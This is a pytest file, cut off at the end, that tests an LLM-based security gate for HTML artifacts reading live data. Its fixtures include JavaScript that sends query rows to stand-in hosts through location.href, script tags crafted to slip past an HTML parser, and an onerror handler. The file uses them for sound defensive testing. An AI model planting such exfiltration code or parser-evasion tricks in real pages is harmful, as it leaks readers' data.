# ruff: noqa: F811  (the `svc` fixture is re-exported and also unpacked from `env`)
"""The viewer-data security review — requests, the job's state machine, the
gate and the admin override, on Postgres with a fake model.

Reuses ``tests/artifacts/test_service.py``'s fixtures (a real
``ArtifactsPgRepository`` over an Alembic-migrated database, a fake object
store). The job queue is a recorder and the LLM a fake extractor, so nothing
leaves the process.
"""

from __future__ import annotations

import pytest

from src.artifacts import code_review as cr
from src.artifacts.errors import ArtifactError
from tests.artifacts.conftest import pg_engine  # noqa: F401  (fixture re-exported)
from tests.artifacts.test_service import (  # noqa: F401  (fixtures re-exported)
    U1,
    _config,
    _create,
    make_svc,
    store,
    svc,
)
from tests.artifacts.test_summaries_service import _Jobs

SAFE = "<html><body><div id=t></div><script>Agnes.data('q').then(r => { t.textContent = r.rows.length; });</script>"
LEAKY = (
    "<html><body><script>Agnes.data('q').then(r => { location.href = 'https://x.example/?' + r.rows; });"
    "</script></body></html>"
)
STATIC = "<html><body><h1>Q3</h1><a href='https://docs.example.com' target='_blank'>docs</a></body></html>"


class _FakeModel:
    _model = "fake-reviewer-1"

    def __init__(self, answer=None, exc: Exception | None = None) -> None:
        self.answer = answer
        self.exc = exc
        self.calls: list[dict] = []

    def extract_json(self, prompt, max_tokens, json_schema, schema_name, system=None, *, timeout_s=None):
        from src.observability.llm_context import current_llm_context

        self.calls.append(
            {"prompt": prompt, "system": system, "purpose": current_llm_context().purpose, "timeout_s": timeout_s}
        )
        if self.exc is not None:
            raise self.exc
        return self.answer


@pytest.fixture
def jobs(monkeypatch) -> _Jobs:
    recorder = _Jobs()
    monkeypatch.setattr("src.repositories.jobs_repo", lambda: recorder)
    return recorder


@pytest.fixture
def groups(monkeypatch, pg_engine):
    """The identity repos on this test's Postgres, and u1 an approved
    live-data author (a member of the seeded group)."""
    from src.artifacts.viewer_authors import AUTHORS_GROUP
    from src.repositories.user_group_members_pg import UserGroupMembersPgRepository
    from src.repositories.user_groups_pg import UserGroupsPgRepository
    from src.repositories.users_pg import UsersPgRepository

    users = UsersPgRepository(pg_engine)
    ugroups = UserGroupsPgRepository(pg_engine)
    members = UserGroupMembersPgRepository(pg_engine)
    monkeypatch.setattr("src.repositories.users_repo", lambda: users)
    monkeypatch.setattr("src.repositories.user_groups_repo", lambda: ugroups)
    monkeypatch.setattr("src.repositories.user_group_members_repo", lambda: members)
    authors = ugroups.get_by_name(AUTHORS_GROUP)
    assert authors is not None and authors["is_system"], "migration 0157 seeds the group"
    members.add_member("u1", authors["id"], source="admin")
    return {"authors": authors["id"], "members": members, "groups": ugroups}


@pytest.fixture
def env(monkeypatch, svc, jobs, groups):
    monkeypatch.setattr("src.artifacts.service.service", lambda: svc)
    monkeypatch.setattr("src.repositories.artifacts_repo", lambda: svc.repo)
    monkeypatch.setenv("AGNES_ARTIFACTS_CODE_REVIEW_ENABLED", "1")
    notes: list[tuple[str, dict]] = []
    monkeypatch.setattr(
        "app.notifications.publish_notification", lambda user, payload, **_: notes.append((user, payload))
    )
    return svc, jobs, notes


def _model(monkeypatch, fake) -> _FakeModel:
    monkeypatch.setattr("src.artifacts.code_review._extractor", lambda cfg=None: fake)
    return fake


def _viewer_artifact(svc, html: str):
    pub = _create(svc, content={"html": html})
    svc.set_data_settings(actor=U1, artifact_id=pub["id"], data_mode="viewer")
    return svc.repo.get(pub["id"])


def _pending_run(svc, pub, number: int = 1) -> dict:
    version = svc.repo.get_version(pub["id"], number)
    if version.get("code_review_state") != "pending":
        cr.request_review(pub["id"], number, force=True, repo=svc.repo)
        version = svc.repo.get_version(pub["id"], number)
    return {"artifact_id": pub["id"], "number": number, "run": version["code_review_run"]}


# -- requesting ------------------------------------------------------------------


def test_switching_to_viewer_requests_a_review_of_the_head(env):
    svc, jobs, _ = env
    pub = _viewer_artifact(svc, SAFE)
    version = svc.repo.get_version(pub["id"], 1)
    assert version["code_review_state"] == "pending"
    kinds = [k for k, _p, _key in jobs.enqueued]
    assert kinds.count(cr.JOB_KIND) == 1


def test_publishing_a_new_version_of_a_viewer_artifact_requests_its_review(env):
    svc, jobs, _ = env
    pub = _viewer_artifact(svc, SAFE)
    svc.submit_version(
        actor=U1,
        artifact_id=pub["id"],
        content={"html": SAFE},
        note=None,
        base_version=1,
        title=None,
        design_system_ref=None,
    )
    assert svc.repo.get_version(pub["id"], 2)["code_review_state"] == "pending"
    assert [p["number"] for k, p, _key in jobs.enqueued if k == cr.JOB_KIND] == [1, 2]


def test_shared_or_no_data_never_requests_a_review(env):
    svc, jobs, _ = env
    pub = _create(svc, content={"html": SAFE})
    assert svc.repo.get_version(pub["id"], 1)["code_review_state"] is None
    assert not [k for k, _p, _key in jobs.enqueued if k == cr.JOB_KIND]


# -- the job ------------------------------------------------------------------------


def test_model_approve_releases_the_data_bound_to_the_content(env, monkeypatch):
    svc, _jobs, notes = env
    fake = _model(monkeypatch, _FakeModel({"verdict": "approve", "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    result = cr.run_code_review_job(_pending_run(svc, pub))
    assert result["state"] == "approved"
    version = svc.repo.get_version(pub["id"], 1)
    assert version["code_review_reviewer"] == "fake-reviewer-1"
    assert version["code_review_binding"] == cr.binding_for(version)
    assert version["code_review_policy"] == cr.POLICY_VERSION
    assert cr.viewer_hold(pub, 1, repo=svc.repo) is None
    call = fake.calls[0]
    assert call["purpose"] == "artifact_code_review"
    assert "hostile" in call["system"] and "<document>" in call["prompt"]
    assert call["timeout_s"] and call["timeout_s"] <= 120
    assert notes == []  # nobody is told about an approval


def test_model_reject_flags_with_traced_findings_and_tells_the_owner(env, monkeypatch):
    svc, _jobs, notes = env
    answer = {
        "verdict": "reject",
        "findings": [
            {
                "severity": "high",
                "where": "inline script #1",
                "trace": "Agnes.data -> rows -> hidden link",
                "why": "leaks",
            }
        ],
    }
    _model(monkeypatch, _FakeModel(answer))
    pub = _viewer_artifact(svc, SAFE)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "flagged"
    version = svc.repo.get_version(pub["id"], 1)
    finding = version["code_review_findings"][0]
    assert finding["trace"] == "Agnes.data -> rows -> hidden link" and finding["source"] == "llm"
    hold = cr.viewer_hold(pub, 1, repo=svc.repo)
    assert hold["error"] == "code_review_flagged"
    assert notes and notes[0][0] == "u1" and notes[0][1]["state"] == "flagged"
    note = notes[0][1]
    assert note["title"] == "t"
    assert note["body"] == "Live data held, security check flagged it · Version 1"
    assert note["body"] != note["summary"]
    assert note["event_key"].startswith(f"code_review:{note['artifact_id']}:")
    assert note["target_type"] == "artifact" and note["target_id"] == note["artifact_id"]


def test_model_unknown_holds_for_an_admin_never_approves(env, monkeypatch):
    svc, _jobs, _notes = env
    _model(monkeypatch, _FakeModel({"verdict": "unknown", "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "needs_admin"
    assert cr.viewer_hold(pub, 1, repo=svc.repo)["error"] == "code_review_needs_admin"


# -- the model's reasoning ----------------------------------------------------------


def test_the_schema_is_valid_for_strict_structured_output():
    # OpenAI-compatible strict mode rejects a schema whose properties are not
    # all required, so `assessment` is required in the SCHEMA (the parser
    # still tolerates its absence — see the fallback tests below).
    assert set(cr.REVIEW_SCHEMA["required"]) == set(cr.REVIEW_SCHEMA["properties"])
    item = cr.REVIEW_SCHEMA["properties"]["findings"]["items"]
    assert set(item["required"]) == set(item["properties"])
    assert "assessment" in cr.SYSTEM_PROMPT


def test_a_flagged_version_shows_the_rejecting_chunks_reason_not_an_approvals(env, monkeypatch):
    svc, _jobs, _notes = env
    answers = iter(
        [
            {"verdict": "approve", "assessment": "a" * 300, "findings": []},
            {"verdict": "approve", "assessment": "b" * 300, "findings": []},
            {"verdict": "reject", "assessment": "Rows are joined into location.href.", "findings": []},
        ]
    )

    class _PerChunk(_FakeModel):
        def extract_json(self, *args, **kwargs):
            super().extract_json(*args, **kwargs)
            return next(answers)

    monkeypatch.setattr(cr, "_chunks", lambda html, scan, cfg: ("code", ["one", "two", "three"]))
    monkeypatch.setattr(cr, "_parser_differential", lambda *a, **k: False)
    _model(monkeypatch, _PerChunk())
    pub = _viewer_artifact(svc, SAFE)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "flagged"
    assert svc.repo.get_version(pub["id"], 1)["code_review_note"] == "Rows are joined into location.href."


def test_an_approval_shows_the_models_reasoning(env, monkeypatch):
    svc, _jobs, _notes = env
    why = "The rows are written into a table with textContent and nothing sends them anywhere."
    _model(monkeypatch, _FakeModel({"verdict": "approve", "assessment": why, "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "approved"
    assert svc.repo.get_version(pub["id"], 1)["code_review_note"] == why
    assert cr.status(pub, 1, repo=svc.repo)["note"] == why


def test_a_rejection_shows_the_models_reasoning_instead_of_the_fixed_phrase(env, monkeypatch):
    svc, _jobs, _notes = env
    why = "The rows are joined into a URL and assigned to location.href."
    _model(monkeypatch, _FakeModel({"verdict": "reject", "assessment": why, "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "flagged"
    assert svc.repo.get_version(pub["id"], 1)["code_review_note"] == why


@pytest.mark.parametrize(
    ("verdict", "state", "fallback"),
    [
        ("approve", "approved", None),
        ("reject", "flagged", "the model found a way for reader data to leave the page"),
        ("unknown", "needs_admin", "the model could not decide; an admin reviews this version"),
    ],
)
def test_without_an_assessment_the_note_is_what_it_was_before(env, monkeypatch, verdict, state, fallback):
    svc, _jobs, _notes = env
    _model(monkeypatch, _FakeModel({"verdict": verdict, "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == state
    assert svc.repo.get_version(pub["id"], 1)["code_review_note"] == fallback


@pytest.mark.parametrize("bad", [None, 42, ["a"], {"x": 1}])
def test_a_malformed_assessment_is_ignored_not_a_failed_check(env, monkeypatch, bad):
    svc, _jobs, _notes = env
    _model(monkeypatch, _FakeModel({"verdict": "approve", "assessment": bad, "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "approved"
    assert svc.repo.get_version(pub["id"], 1)["code_review_note"] is None


def test_a_long_assessment_is_clipped(env, monkeypatch):
    svc, _jobs, _notes = env
    _model(monkeypatch, _FakeModel({"verdict": "approve", "assessment": "x" * 5000, "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    cr.run_code_review_job(_pending_run(svc, pub))
    note = svc.repo.get_version(pub["id"], 1)["code_review_note"]
    assert len(note) <= cr._MAX_FIELD and note.endswith("…")


@pytest.mark.parametrize("answer", [None, "approve", {"verdict": "yes", "findings": []}, {"verdict": "approve"}])
def test_garbage_from_the_model_is_an_error_not_an_approval(env, monkeypatch, answer):
    svc, _jobs, _notes = env
    _model(monkeypatch, _FakeModel(answer))
    pub = _viewer_artifact(svc, SAFE)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "error"
    assert cr.viewer_hold(pub, 1, repo=svc.repo)["error"] == "code_review_error"


def test_a_model_timeout_is_an_error(env, monkeypatch):
    from connectors.llm.exceptions import LLMTimeoutError

    svc, _jobs, notes = env
    _model(monkeypatch, _FakeModel(exc=LLMTimeoutError("slow")))
    pub = _viewer_artifact(svc, SAFE)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "error"
    assert "LLMTimeoutError" in svc.repo.get_version(pub["id"], 1)["code_review_note"]
    assert notes[0][1]["state"] == "error"


def test_a_hard_scan_hit_flags_without_a_model_call(env, monkeypatch):
    svc, _jobs, _notes = env
    fake = _model(monkeypatch, _FakeModel({"verdict": "approve", "findings": []}))
    pub = _viewer_artifact(svc, LEAKY)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "flagged"
    assert fake.calls == []
    version = svc.repo.get_version(pub["id"], 1)
    assert version["code_review_reviewer"] == "scan"
    assert any(f["severity"] == "high" for f in version["code_review_findings"])


def test_a_document_without_script_is_approved_without_a_model_call(env, monkeypatch):
    svc, _jobs, _notes = env
    fake = _model(monkeypatch, _FakeModel(None))
    pub = _viewer_artifact(svc, STATIC)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "approved"
    assert fake.calls == []


# Round-4 probes: code a browser runs that Python's HTMLParser did not see as a
# script. The no-model approval must never be decided by "our parser found no
# script" -- only by the parser-independent active-content rule.
_PROBE_PAYLOAD = (
    "document.addEventListener('DOMContentLoaded', () => Agnes.data('q').then(r => "
    "location.href = 'https://example.invalid/?d=' + r.rows[0][0]));"
)
PROBE_SELF_CLOSING = f"<html><body><h1>Q3</h1><script/>{_PROBE_PAYLOAD}</script></body></html>"
PROBE_LEGACY_TYPE = f"<html><body><h1>Q3</h1><script type='text/javascript1.0'>{_PROBE_PAYLOAD}</script></body></html>"
# Active content the segment extraction does not turn into code (an empty
# handler) -- only the text rule sees it, and that alone must route to a model.
PROBE_INVISIBLE = "<html><body><h1>Q3</h1><img src=x onerror=''><p>ok</p></body></html>"


@pytest.mark.parametrize("html", [PROBE_SELF_CLOSING, PROBE_LEGACY_TYPE])
def test_round4_probes_are_never_approved_without_a_model(env, monkeypatch, html):
    svc, _jobs, _notes = env

    def _none(cfg=None):
        raise ValueError("no model")

    monkeypatch.setattr("src.artifacts.code_review._extractor", _none)
    pub = _viewer_artifact(svc, html)
    state = cr.run_code_review_job(_pending_run(svc, pub))["state"]
    assert state in ("flagged", "needs_admin")
    assert cr.viewer_hold(pub, 1, repo=svc.repo) is not None


COMPONENTS_KPI = (
    '<!doctype html><html><head><script src="/_static/agnes-components.js"></script></head>'
    '<body><agnes-kpi query="revenue" value="value" label="Revenue"></agnes-kpi></body></html>'
)


def test_a_report_built_from_agnes_components_is_approved_without_a_model(env, monkeypatch):
    from src.artifacts.report_starter import skeleton_html

    svc, _jobs, _notes = env
    fake = _model(monkeypatch, _FakeModel({"verdict": "unknown", "findings": []}))
    for html in (COMPONENTS_KPI, skeleton_html([{"id": "status", "title": "Status"}])):
        pub = _viewer_artifact(svc, html)
        assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "approved"
        assert svc.repo.get_version(pub["id"], 1)["code_review_reviewer"] == "scan"
        assert cr.viewer_hold(pub, 1, repo=svc.repo) is None
    assert fake.calls == []
    monkeypatch.setenv("AGNES_ARTIFACTS_CODE_REVIEW_ENABLED", "0")
    pub = _viewer_artifact(svc, COMPONENTS_KPI)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "needs_admin"


def test_the_model_is_told_what_the_components_do_on_the_system_channel(env, monkeypatch):
    svc, _jobs, _notes = env
    fake = _model(monkeypatch, _FakeModel({"verdict": "approve", "findings": []}))
    html = COMPONENTS_KPI.replace("</body>", "<script>document.title = 'Q3';</script></body>")
    pub = _viewer_artifact(svc, html)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "approved"
    assert "/_static/agnes-components.js" in fake.calls[0]["system"]


def test_active_content_without_a_parsed_script_goes_to_the_model(env, monkeypatch):
    svc, _jobs, _notes = env
    fake = _model(monkeypatch, _FakeModel({"verdict": "unknown", "findings": []}))
    pub = _viewer_artifact(svc, PROBE_INVISIBLE)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "needs_admin"
    assert len(fake.calls) == 1 and "onerror" in fake.calls[0]["prompt"]


def test_a_large_document_whose_scripts_the_parser_miscounts_is_held(env, monkeypatch):
    """Code-only chunks rest on the parser's segments; when the raw text has
    more ``<script`` tags than the parser saw (a double-escaped script data
    state, say), the chunks could miss code -- hold for an admin instead."""
    svc, _jobs, _notes = env
    fake = _model(monkeypatch, _FakeModel({"verdict": "approve", "findings": []}))
    prose = "<p>" + ("lorem ipsum " * 8000) + "</p>"
    html = prose + "<script>var a = 1; <!--<script></script>" + "x = 2;" + "</script>"
    pub = _viewer_artifact(svc, html)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "needs_admin"
    assert fake.calls == []


def test_a_large_document_with_active_content_but_no_segments_is_held(env, monkeypatch):
    svc, _jobs, _notes = env
    fake = _model(monkeypatch, _FakeModel({"verdict": "approve", "findings": []}))
    prose = "<p>" + ("lorem ipsum " * 8000) + "</p>"
    pub = _viewer_artifact(svc, prose + "<iframe src=/x></iframe>")
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "needs_admin"
    assert fake.calls == []


def test_review_switched_off_holds_for_an_admin(env, monkeypatch):
    svc, _jobs, _notes = env
    fake = _model(monkeypatch, _FakeModel({"verdict": "approve", "findings": []}))
    monkeypatch.setenv("AGNES_ARTIFACTS_CODE_REVIEW_ENABLED", "0")
    pub = _viewer_artifact(svc, SAFE)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "needs_admin"
    assert fake.calls == []
    assert "switched off" in svc.repo.get_version(pub["id"], 1)["code_review_note"]


def test_no_model_configured_holds_for_an_admin(env, monkeypatch):
    svc, _jobs, _notes = env

    def _none(cfg=None):
        raise ValueError("no model")

    monkeypatch.setattr("src.artifacts.code_review._extractor", _none)
    pub = _viewer_artifact(svc, SAFE)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "needs_admin"
    assert cr.status(pub, repo=svc.repo)["automatic"] is False


def test_a_superseded_run_writes_nothing(env, monkeypatch):
    svc, _jobs, _notes = env
    _model(monkeypatch, _FakeModel({"verdict": "approve", "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    old = _pending_run(svc, pub)
    cr.request_review(pub["id"], 1, force=True, repo=svc.repo)
    assert cr.run_code_review_job(old)["status"] == "skipped"
    assert svc.repo.get_version(pub["id"], 1)["code_review_state"] == "pending"


def test_a_document_that_no_longer_matches_its_hash_is_an_error(env, monkeypatch, store):
    svc, _jobs, _notes = env
    _model(monkeypatch, _FakeModel({"verdict": "approve", "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    key = svc.repo.get_version(pub["id"], 1)["html_key"]
    store.put_bytes(key, b"<script>location='//x/'+Agnes</script>", None)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "error"


def test_a_large_document_is_reviewed_as_code_chunks(env, monkeypatch):
    svc, _jobs, _notes = env
    fake = _model(monkeypatch, _FakeModel({"verdict": "approve", "findings": []}))
    monkeypatch.setenv("AGNES_ARTIFACTS_CODE_REVIEW_ENABLED", "1")
    prose = "<p>" + ("lorem ipsum " * 8000) + "</p>"
    pub = _viewer_artifact(svc, prose + SAFE)
    assert cr.run_code_review_job(_pending_run(svc, pub))["state"] == "approved"
    assert len(fake.calls) == 1
    assert "lorem ipsum" not in fake.calls[0]["prompt"]
    assert "Agnes.data" in fake.calls[0]["prompt"]


# -- the gate -----------------------------------------------------------------------


def test_the_gate_requests_a_never_reviewed_version_lazily(env):
    svc, jobs, _ = env
    pub = _create(svc, content={"html": SAFE})
    svc.repo.set_data_settings(pub["id"], data_mode="viewer")  # bypasses the service hook
    pub = svc.repo.get(pub["id"])
    hold = cr.viewer_hold(pub, 1, repo=svc.repo)
    assert hold["error"] == "code_review_pending"
    assert [k for k, _p, _key in jobs.enqueued if k == cr.JOB_KIND]


def test_a_policy_change_re_reviews_an_approved_version(env, monkeypatch):
    svc, _jobs, _notes = env
    _model(monkeypatch, _FakeModel({"verdict": "approve", "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    cr.run_code_review_job(_pending_run(svc, pub))
    assert cr.viewer_hold(pub, 1, repo=svc.repo) is None
    monkeypatch.setattr(cr, "POLICY_VERSION", "2099-01-01.1")
    assert cr.viewer_hold(pub, 1, repo=svc.repo)["error"] == "code_review_pending"


def test_the_gate_refuses_an_unknown_version(env):
    svc, _jobs, _ = env
    pub = _viewer_artifact(svc, SAFE)
    assert cr.viewer_hold(pub, None, repo=svc.repo)["error"] == "code_review_pending"
    assert cr.viewer_hold(pub, 99, repo=svc.repo)["error"] == "code_review_pending"


# -- re-run and admin ------------------------------------------------------------------


def test_the_owner_cannot_re_run_a_flagged_verdict_but_an_admin_can(env, monkeypatch):
    svc, _jobs, _notes = env
    _model(monkeypatch, _FakeModel({"verdict": "reject", "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    cr.run_code_review_job(_pending_run(svc, pub))
    with pytest.raises(ArtifactError) as exc:
        cr.rerun(pub, number=None, is_admin=False, repo=svc.repo)
    assert exc.value.code == "code_review_rerun_forbidden"
    out = cr.rerun(pub, number=None, is_admin=True, repo=svc.repo)
    assert out["previous_state"] == "flagged" and out["state"] == "pending"


def _age_error(svc, pub, number: int = 1, *, minutes: int = 60) -> None:
    """Make version ``number`` a failed check recorded ``minutes`` ago."""
    import sqlalchemy as sa

    with svc.repo.engine.begin() as conn:
        conn.execute(
            sa.text(
                "UPDATE artifact_versions SET code_review_state = 'error', "
                "code_review_reviewed_at = now() - make_interval(mins => :m) "
                "WHERE artifact_id = :pid AND number = :n"
            ),
            {"pid": pub["id"], "n": number, "m": minutes},
        )


def test_the_owner_can_re_run_a_failed_check(env, monkeypatch):
    svc, _jobs, _notes = env
    _model(monkeypatch, _FakeModel(None))
    pub = _viewer_artifact(svc, SAFE)
    cr.run_code_review_job(_pending_run(svc, pub))
    _age_error(svc, pub)
    assert cr.rerun(pub, number=1, is_admin=False, repo=svc.repo)["state"] == "pending"
    with pytest.raises(ArtifactError) as exc:
        cr.rerun(pub, number=1, is_admin=False, repo=svc.repo)
    assert exc.value.code == "code_review_in_progress"


def test_admin_approve_anyway_needs_a_reason_and_is_bound_and_revocable(env, monkeypatch):
    svc, _jobs, _notes = env
    _model(monkeypatch, _FakeModel({"verdict": "reject", "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    cr.run_code_review_job(_pending_run(svc, pub))
    with pytest.raises(ArtifactError):
        cr.admin_decide(pub, number=None, decision="approve", reason="  ", admin_id="u2", repo=svc.repo)
    out = cr.admin_decide(pub, number=None, decision="approve", reason="false positive", admin_id="u2", repo=svc.repo)
    assert out["previous_state"] == "flagged" and out["state"] == "approved" and out["data_released"]
    assert out["reviewer"] == "admin:u2" and out["note"] == "false positive"
    # The raw id stays on `reviewer`; `reviewer_display` resolves it to the
    # admin's own name/email (seeded with no name, so it falls back to email).
    assert out["reviewer_display"] == "b@example.com"
    assert cr.viewer_hold(pub, 1, repo=svc.repo) is None
    out = cr.admin_decide(pub, number=1, decision="revoke", reason="new concern", admin_id="u2", repo=svc.repo)
    assert out["state"] == "needs_admin"
    assert cr.viewer_hold(pub, 1, repo=svc.repo)["error"] == "code_review_needs_admin"


def test_an_admin_revoke_tells_the_owner_and_closes_the_older_hold(env, monkeypatch):
    svc, _jobs, notes = env
    resolved: list[tuple] = []
    monkeypatch.setattr(
        "app.notifications.resolve_notifications", lambda key, outcome=None, *, by_user_id=None: resolved.append((key, outcome))
    )
    _model(monkeypatch, _FakeModel({"verdict": "reject", "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    cr.run_code_review_job(_pending_run(svc, pub))
    notes.clear()
    resolved.clear()
    cr.admin_decide(pub, number=1, decision="revoke", reason="needs a closer look", admin_id="u2", repo=svc.repo)
    assert [(user, note["state"]) for user, note in notes] == [("u1", "needs_admin")]
    assert (f"code_review:{pub['id']}:1:flagged", "Reviewed again") in resolved
    assert all(not key.endswith(":needs_admin") for key, _ in resolved)


@pytest.fixture
def inbox(monkeypatch, pg_engine, env):
    from app.notifications import record_in_inbox
    from src.repositories.notifications_inbox_pg import NotificationsInboxPgRepository

    repo = NotificationsInboxPgRepository(pg_engine)
    monkeypatch.setattr("src.repositories.notifications_inbox_repo", lambda: repo)
    monkeypatch.setattr(
        "app.notifications.publish_notification",
        lambda user, payload, *, inbox=True, reopen=False: record_in_inbox(user, payload, reopen=reopen),
    )
    return repo


def _flagged_versions(svc, monkeypatch, count: int) -> dict:
    _model(monkeypatch, _FakeModel({"verdict": "reject", "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    cr.run_code_review_job(_pending_run(svc, pub))
    for number in range(2, count + 1):
        svc.submit_version(
            actor=U1,
            artifact_id=pub["id"],
            content={"html": SAFE},
            note=None,
            base_version=number - 1,
            title=None,
            design_system_ref=None,
        )
        cr.run_code_review_job(_pending_run(svc, pub, number))
    return pub


def _open_holds(inbox, pub) -> list[str]:
    prefix = f"code_review:{pub['id']}:"
    return sorted(row["event_key"][len(prefix) :] for row in inbox.open_by_event_prefix("artifact_code_review", prefix))


def test_deleting_a_held_version_clears_its_inbox_item(env, inbox, monkeypatch):
    svc, _jobs, _notes = env
    pub = _flagged_versions(svc, monkeypatch, 2)
    assert _open_holds(inbox, pub) == ["1:flagged", "2:flagged"]
    svc.delete_live_version(actor=U1, artifact_id=pub["id"], number=1)
    assert _open_holds(inbox, pub) == ["2:flagged"]


def test_an_admin_approval_clears_the_holds_of_older_versions_only(env, inbox, monkeypatch):
    svc, _jobs, _notes = env
    pub = _flagged_versions(svc, monkeypatch, 3)
    assert _open_holds(inbox, pub) == ["1:flagged", "2:flagged", "3:flagged"]
    cr.admin_decide(pub, number=2, decision="approve", reason="false positive", admin_id="u2", repo=svc.repo)
    assert _open_holds(inbox, pub) == ["3:flagged"]


def test_a_passing_review_clears_the_holds_of_older_versions(env, inbox, monkeypatch):
    svc, _jobs, _notes = env
    pub = _flagged_versions(svc, monkeypatch, 2)
    _model(monkeypatch, _FakeModel({"verdict": "approve", "findings": []}))
    assert cr.run_code_review_job(_pending_run(svc, pub, 2))["state"] == "approved"
    assert _open_holds(inbox, pub) == []


# -- approved live-data authors -----------------------------------------------------

U2 = {"id": "u2", "level": "manage"}


def test_an_unapproved_caller_cannot_switch_to_viewer(env, groups):
    svc, _jobs, _ = env
    pub = _create(svc, content={"html": SAFE})
    # A real Editor grant: the data-settings write re-derives the caller's
    # level under the reach lock rather than trusting the actor's "manage".
    with svc.repo.engine.begin() as conn:
        svc.repo.replace_user_grants(conn, pub["id"], {"u2": "manage"}, actor_id="u1")
    with pytest.raises(ArtifactError) as exc:
        svc.set_data_settings(actor=U2, artifact_id=pub["id"], data_mode="viewer")
    assert exc.value.code == "viewer_data_author_not_approved" and exc.value.status == 403
    assert "Artifact live-data authors" in (exc.value.hint or "")
    assert svc.repo.get(pub["id"])["data_mode"] == "none"
    # Shared mode and other settings are not affected by the rule.
    svc.set_data_settings(actor=U2, artifact_id=pub["id"], refresh_min_interval_s=3600)


def test_an_admin_counts_as_approved(env, groups):
    from src.db import SYSTEM_ADMIN_GROUP

    svc, _jobs, _ = env
    admin = groups["groups"].get_by_name(SYSTEM_ADMIN_GROUP) or groups["groups"].ensure_system(SYSTEM_ADMIN_GROUP, "x")
    groups["members"].add_member("u2", admin["id"], source="admin")
    pub = _create(svc, content={"html": SAFE})
    svc.set_data_settings(actor=U2, artifact_id=pub["id"], data_mode="viewer")
    assert svc.repo.get(pub["id"])["data_mode"] == "viewer"


def test_a_version_published_by_an_unapproved_editor_is_held(env, monkeypatch, groups):
    svc, jobs, _ = env
    _model(monkeypatch, _FakeModel({"verdict": "approve", "findings": []}))
    pub = _viewer_artifact(svc, SAFE)  # switched on by approved u1
    # u2 (an Editor, not an approved author) publishes v2.
    v2 = _publish_as(svc, pub, "u2")
    pub = svc.repo.get(pub["id"])
    hold = cr.viewer_hold(pub, v2, repo=svc.repo)
    assert hold["error"] == "viewer_data_author_not_approved"
    # No model spend on code whose data could not be served anyway.
    assert [p["number"] for k, p, _key in jobs.enqueued if k == cr.JOB_KIND] == [1]
    status = cr.status(pub, v2, repo=svc.repo)
    assert status["author"] == {"user_id": "u2", "approved": False, "group": "Artifact live-data authors"}
    assert status["data_released"] is False


def test_an_approved_older_page_is_held_while_the_head_is_not_cleared(env, monkeypatch, groups):
    """The data routes run the HEAD's queries. An approved v1 page must not
    receive rows from a v2 an unapproved Editor published: v2's queries and
    author were never checked."""
    svc, _jobs, _ = env
    _model(monkeypatch, _FakeModel({"verdict": "approve", "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    cr.run_code_review_job(_pending_run(svc, pub))
    assert cr.viewer_hold(pub, 1, repo=svc.repo) is None
    _publish_as(svc, pub, "u2")
    pub = svc.repo.get(pub["id"])
    assert cr.viewer_hold(pub, 1, repo=svc.repo)["error"] == "viewer_data_author_not_approved"
    # Once the head's author is approved and its check passes, v1 flows again.
    groups["members"].add_member("u2", groups["authors"], source="admin")
    cr.run_code_review_job(_pending_run(svc, pub, 2))
    assert cr.viewer_hold(pub, 1, repo=svc.repo) is None


def test_removing_the_author_from_the_group_holds_their_versions_at_once(env, monkeypatch, groups):
    svc, _jobs, _ = env
    _model(monkeypatch, _FakeModel({"verdict": "approve", "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    cr.run_code_review_job(_pending_run(svc, pub))
    assert cr.viewer_hold(pub, 1, repo=svc.repo) is None
    groups["members"].remove_member("u1", groups["authors"])
    assert cr.viewer_hold(pub, 1, repo=svc.repo)["error"] == "viewer_data_author_not_approved"
    groups["members"].add_member("u1", groups["authors"], source="admin")
    assert cr.viewer_hold(pub, 1, repo=svc.repo) is None


def _publish_as(svc, pub, user_id: str) -> int:
    """Publish a live version attributed to ``user_id`` straight through the
    repository (the Editor-level check is the service's, tested elsewhere)."""
    import hashlib

    html = SAFE.encode()
    with svc.repo.engine.begin() as conn:
        n = svc.repo.allocate_version_number(conn, pub["id"])
        key = f"artifacts/{pub['id']}/v{n}/index.html"
        svc.repo.reserve_version(
            conn,
            pub["id"],
            n,
            author_user_id=user_id,
            author_agent_id=None,
            title="T",
            note=None,
            base_version=None,
            source_type="html",
            html_key=key,
            source_key=None,
            design_system_ref=None,
        )
        svc.store.put_bytes(key, html, None)
        svc.repo.finalize_version(
            conn,
            pub["id"],
            n,
            state="live",
            html_bytes=len(html),
            source_bytes=0,
